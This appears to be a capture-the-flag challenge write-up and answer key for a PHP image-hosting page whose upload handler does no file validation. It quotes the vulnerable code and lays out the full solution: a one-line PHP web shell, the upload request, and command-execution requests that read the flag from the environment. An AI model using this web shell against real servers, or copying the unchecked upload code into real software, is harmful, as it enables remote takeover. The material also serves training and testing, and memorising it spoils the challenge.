# ACAP-022 — Image Hosting Portal

**Difficulty:** 2 — Practitioner
**Type:** offensive

## Scenario

A simple image-hosting page at `index.php` lets visitors upload image files that are then displayed back in the browser. Uploaded files are stored under the publicly accessible `/upload/` directory. The flag is injected at build time into the `$FLAG` environment variable on the container.

## Vulnerability

The upload handler in `index.php` performs no validation whatsoever on the uploaded file — not the MIME type, not the extension, not file content. It moves the temporary upload directly to `/var/www/html/upload/<original filename>` and the web server (PHP 7.1 / Apache) will execute any `.php` file placed under the document root:

```php
$full_path = $path . basename($_FILES["userfile"]["name"]);
if (move_uploaded_file($_FILES['userfile']['tmp_name'], $full_path)) {
```

An attacker can upload a `.php` web shell, then request it at `/upload/shell.php` to achieve remote code execution and read the flag from the environment.

## Attack Path

1. Create a PHP web shell file locally, e.g. `shell.php`:
   ```php
   <?php system($_GET['cmd']); ?>
   ```
2. Submit a `POST /index.php` multipart form request with `Content-Type: multipart/form-data`, setting `userfile` to the `shell.php` file. The server saves it to `/var/www/html/upload/shell.php`.
3. Request `GET /upload/shell.php?cmd=printenv+FLAG` (or `cat+/proc/1/environ`). Apache executes the PHP file and the flag is printed in the response body.

## Flag Location

Environment variable `FLAG` on the container, readable via RCE at `GET /upload/shell.php?cmd=printenv+FLAG`.
